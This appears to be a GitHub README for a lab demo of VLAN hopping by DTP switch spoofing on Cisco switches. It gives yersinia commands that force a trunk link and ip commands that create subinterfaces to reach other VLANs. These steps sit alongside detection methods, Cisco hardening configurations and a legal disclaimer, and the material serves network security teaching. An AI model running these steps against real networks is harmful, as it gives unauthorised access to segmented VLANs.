# VLAN Hopping Attack - Switch Spoofing Demo

![Network Security](https://img.shields.io/badge/Security-Network-red)
![VLAN](://img.shields.ihttpso/badge/Attack-VLAN%20Hopping-orange)
![Protocol](https://img.shields.io/badge/Protocol-DTP-blue)

A comprehensive demonstration of VLAN hopping via DTP (Dynamic Trunking Protocol) switch spoofing attack for educational and authorized penetration testing purposes.

## 📋 Table of Contents

- [Overview](#overview)
- [Network Topology](#network-topology)
- [Attack Methodology](#attack-methodology)
- [Prerequisites](#prerequisites)
- [Installation](#installation)
- [Usage](#usage)
- [Attack Demonstration](#attack-demonstration)
- [Detection and Prevention](#detection-and-prevention)
- [Legal Disclaimer](#legal-disclaimer)
- [References](#references)

## 🔍 Overview

VLAN hopping is a Layer 2 network attack that exploits misconfigurations in VLAN implementations. This repository demonstrates the **Switch Spoofing** technique, where an attacker negotiates a trunk link with a switch using DTP (Dynamic Trunking Protocol) to gain access to multiple VLANs.

### What is Switch Spoofing?

Switch spoofing occurs when an attacker:
1. Sends DTP frames to negotiate trunking with a switch
2. Establishes a trunk link if the switch port is in dynamic mode
3. Gains access to all VLANs carried on that trunk
4. Can send and receive traffic across multiple VLANs

## 🗺️ Network Topology

![Network Topology](./Topology.png)

**Network Setup:**
- **Switch:** Cisco Catalyst with DTP enabled
- **Attacker VM:** Kali Linux (VLAN 10)
- **Target Servers:** Multiple VLANs (VLAN 20, 30, 40)
- **Connection:** Attacker connected to misconfigured access port

## ⚙️ Prerequisites

### Hardware/Virtual Environment
- Cisco switch (physical or GNS3/EVE-NG simulation)
- Kali Linux VM or any Linux distribution
- Network connectivity to switch

### Software Requirements
```bash
# Required packages
- yersinia (DTP attack tool)
- tcpdump (traffic capture)
- wireshark (traffic analysis)
- scapy (packet crafting)
- ethtool (link verification)
```

### Network Requirements
- Switch port configured with dynamic trunking mode
- Physical or virtual connection to the switch
- DTP enabled on switch port (vulnerable configuration)

## 📦 Installation

### 1. Clone the Repository
```bash
git clone https://github.com/yourusername/vlan-hopping-switch-spoofing.git
cd vlan-hopping-switch-spoofing
```

### 2. Install Dependencies
```bash
# Update package list
sudo apt update

# Install required tools
sudo apt install -y yersinia tcpdump wireshark ethtool python3-scapy

# Verify installations
yersinia -help
tcpdump --version
```

### 3. Verify Network Connectivity
```bash
# Check interface status
ip link show eth0

# Verify link detection
sudo ethtool eth0 | grep "Link detected"

# Should show: Link detected: yes
```

## 🚀 Usage

### Step 1: Verify Initial VLAN Assignment

```bash
# Check current VLAN
ip addr show eth0

# Capture initial traffic
sudo tcpdump -i eth0 -c 20
```

### Step 2: Launch Yersinia Interactive Mode

```bash
# Start Yersinia interactive interface
sudo yersinia -I
```

**Navigation:**
1. Press `d` for DTP protocol
2. Press `1` for "Enable trunking" attack
3. Select interface `eth0`
4. Attack launches automatically

### Step 3: Alternative - Command Line Attack

```bash
# Direct DTP switch spoofing attack
sudo yersinia dtp -attack 1 -interface eth0
```

### Step 4: Verify Trunk Establishment

```bash
# Check for 802.1Q tagged frames
sudo tcpdump -i eth0 -e -vv

# Monitor VLAN tags
sudo tcpdump -i eth0 vlan -c 20
```

## 🎯 Attack Demonstration

### Initial State - Before Attack

![Before Attack](./Attack.png)

**Characteristics:**
- Attacker on VLAN 10 (access mode)
- Cannot communicate with other VLANs
- Limited network visibility
- Standard access port behavior

### Attack Execution

![During Attack](./Attack-1.png)

**Attack Process:**
```bash
# 1. Launch DTP negotiation
sudo yersinia dtp -attack 1 -interface eth0

# 2. Monitor DTP frames
sudo tcpdump -i eth0 -nn ether dst 01:00:0c:cc:cc:cc -vv

# 3. Observe trunk negotiation
# DTP Desirable frames sent
# Switch responds with DTP packets
# Trunk link established
```

**Expected Output:**
```
[*] Sending DTP Desirable packets...
[*] Interface eth0 negotiating trunk...
[*] Trunk established successfully!
```

### Post-Attack - Trunk Established

![Trunk Established](./Trunk.png)

**Successful Indicators:**
- 802.1Q VLAN tags visible in traffic
- Access to multiple VLANs (10, 20, 30, 40)
- Can send/receive tagged frames
- Full VLAN hopping capability achieved

### Accessing Other VLANs

```bash
# Create VLAN subinterfaces
sudo ip link add link eth0 name eth0.20 type vlan id 20
sudo ip link add link eth0 name eth0.30 type vlan id 30

# Assign IP addresses
sudo ip addr add 192.168.20.50/24 dev eth0.20
sudo ip addr add 192.168.30.50/24 dev eth0.30

# Bring interfaces up
sudo ip link set dev eth0.20 up
sudo ip link set dev eth0.30 up

# Test connectivity
ping -c 4 192.168.20.1  # Gateway in VLAN 20
ping -c 4 192.168.30.1  # Gateway in VLAN 30
```

## 🛡️ Detection and Prevention

### Detection Methods

#### 1. Monitor DTP Frames
```bash
# Capture DTP traffic
sudo tcpdump -i eth0 -nn ether dst 01:00:0c:cc:cc:cc -w dtp_capture.pcap

# Analyze in Wireshark
wireshark dtp_capture.pcap
```

#### 2. Check Switch Port Status
```cisco
! On Cisco switch
show interfaces trunk
show interfaces switchport
show dtp interface GigabitEthernet0/1
```

#### 3. SNMP Monitoring
```bash
# Monitor trunk port changes
snmpwalk -v2c -c public <switch-ip> ifOperStatus
```

### Prevention Measures

#### 1. Disable DTP on Access Ports
```cisco
! Cisco switch configuration
interface GigabitEthernet0/1
 switchport mode access
 switchport access vlan 10
 switchport nonegotiate
 spanning-tree portfast
 spanning-tree bpduguard enable
```

#### 2. Explicitly Configure Trunk Ports
```cisco
! For legitimate trunk ports
interface GigabitEthernet0/24
 switchport mode trunk
 switchport nonegotiate
 switchport trunk allowed vlan 10,20,30
 switchport trunk native vlan 999
```

#### 3. Use Port Security
```cisco
interface GigabitEthernet0/1
 switchport port-security
 switchport port-security maximum 1
 switchport port-security violation shutdown
 switchport port-security mac-address sticky
```

#### 4. Implement 802.1X Authentication
```cisco
! Enable 802.1X
aaa new-model
aaa authentication dot1x default group radius

interface GigabitEthernet0/1
 authentication port-control auto
 dot1x pae authenticator
```

#### 5. Deploy VACLs
```cisco
! VLAN Access Control Lists
vlan access-map PROTECT_VLANS 10
 match ip address ALLOWED_TRAFFIC
 action forward

vlan access-map PROTECT_VLANS 20
 action drop

vlan filter PROTECT_VLANS vlan-list 10,20,30
```

### Security Hardening Script

```bash
#!/bin/bash
# Cisco switch hardening against VLAN hopping

# For each access port (adjust interface range as needed)
for port in {1..24}; do
  cat << EOF
interface GigabitEthernet0/$port
 switchport mode access
 switchport access vlan 10
 switchport nonegotiate
 spanning-tree portfast
 spanning-tree bpduguard enable
 no cdp enable
!
EOF
done

# For trunk ports (if needed)
cat << EOF
interface GigabitEthernet0/48
 switchport mode trunk
 switchport nonegotiate
 switchport trunk allowed vlan 10,20,30
 switchport trunk native vlan 999
!
EOF
```

## 🔬 Lab Setup Guide

### GNS3 Topology Setup

1. **Add Devices:**
   - 1x Cisco Switch (C3725 or IOSvL2)
   - 1x Linux VM (Kali/Ubuntu)
   - Configure connections

2. **Switch Configuration:**
```cisco
! Create VLANs
vlan 10
 name ATTACKER_VLAN
vlan 20
 name TARGET_VLAN
vlan 30
 name SERVERS_VLAN

! Configure vulnerable port (for demo only!)
interface GigabitEthernet0/1
 switchport mode dynamic desirable
 description "VULNERABLE - For testing only"

! Configure secure ports
interface range GigabitEthernet0/2-24
 switchport mode access
 switchport access vlan 10
 switchport nonegotiate
```

3. **Linux VM Setup:**
```bash
# Configure network interface
sudo ip addr add 192.168.10.50/24 dev eth0
sudo ip link set eth0 up
sudo ip route add default via 192.168.10.1
```

## 📊 Traffic Analysis

### Wireshark Filters

```
# View DTP frames
dtp

# View 802.1Q tagged traffic
vlan

# View specific VLAN
vlan.id == 20

# View trunk negotiations
dtp.tlv_type == 0x0001
```

### Expected Packet Flow

```
1. Attacker → Switch: DTP Desirable
2. Switch → Attacker: DTP Desirable/Auto
3. Trunk Established
4. Attacker → Switch: 802.1Q Tagged Frames (multiple VLANs)
5. Switch → Attacker: Tagged frames from all VLANs
```

## ⚠️ Legal Disclaimer

**IMPORTANT:** This repository is for **EDUCATIONAL PURPOSES ONLY**.

### Authorized Use Only

- ✅ Personal lab environments
- ✅ Authorized penetration testing with written permission
- ✅ Network security training and education
- ✅ Research in controlled environments

### Prohibited Activities

- ❌ Unauthorized access to networks
- ❌ Attacking production systems without permission
- ❌ Any illegal or malicious activities
- ❌ Violating computer fraud and abuse laws

**By using this code, you agree to:**
1. Only use it on networks you own or have explicit written authorization to test
2. Comply with all applicable laws and regulations
3. Take full responsibility for your actions
4. Not hold the author liable for any misuse

Unauthorized network attacks are **illegal** in most jurisdictions and can result in criminal prosecution.

## 📚 References

### Documentation
- [Cisco VLAN Security Best Practices](https://www.cisco.com/c/en/us/support/docs/lan-switching/8021q/17056-741-4.html)
- [Understanding DTP](https://www.cisco.com/c/en/us/td/docs/switches/lan/catalyst3750/software/release/12-2_55_se/configuration/guide/scg3750/swvlan.html)
- [VLAN Hopping Attack and Mitigation](https://www.sans.org/reading-room/whitepapers/attacking/vlan-hopping-attack-mitigation-37353)

### Tools
- [Yersinia Official Documentation](https://github.com/tomac/yersinia)
- [Scapy Documentation](https://scapy.readthedocs.io/)
- [Wireshark User Guide](https://www.wireshark.org/docs/)

### Standards
- [IEEE 802.1Q - VLAN Tagging](https://standards.ieee.org/standard/802_1Q-2018.html)
- [RFC 3069 - VLAN Aggregation](https://datatracker.ietf.org/doc/html/rfc3069)

## 🤝 Contributing

Contributions are welcome! Please follow these guidelines:

1. Fork the repository
2. Create a feature branch (`git checkout -b feature/improvement`)
3. Commit your changes (`git commit -am 'Add new feature'`)
4. Push to the branch (`git push origin feature/improvement`)
5. Create a Pull Request

### Contribution Areas
- Additional attack vectors
- Improved detection methods
- Better documentation
- Lab setup guides
- Defense mechanisms

## 📝 License

This project is licensed under the MIT License - see the [LICENSE](LICENSE) file for details.

## 👤 Author

**Your Name**
- GitHub: [@yourusername](https://github.com/yourusername)
- Email: your.email@example.com

## 🙏 Acknowledgments

- Cisco for comprehensive VLAN documentation
- Yersinia development team
- Network security community
- Educational institutions promoting ethical hacking

---

**Remember:** With great power comes great responsibility. Use this knowledge ethically and legally.

## 📸 Screenshots

### Network Topology
![Topology](./Topology.png)
*Lab network setup showing switch, attacker VM, and target VLANs*

### Attack Phase 1
![Attack Initial](./Attack.png)
*Initial state - Attacker on VLAN 10 access port*

### Attack Phase 2
![Attack Progress](./Attack-1.png)
*DTP negotiation in progress - trunk establishment*

### Successful Trunk
![Trunk Established](./Trunk.png)
*Trunk successfully established - access to all VLANs*

---

**Last Updated:** January 2026  
**Version:** 1.0.0  
**Status:** Active Development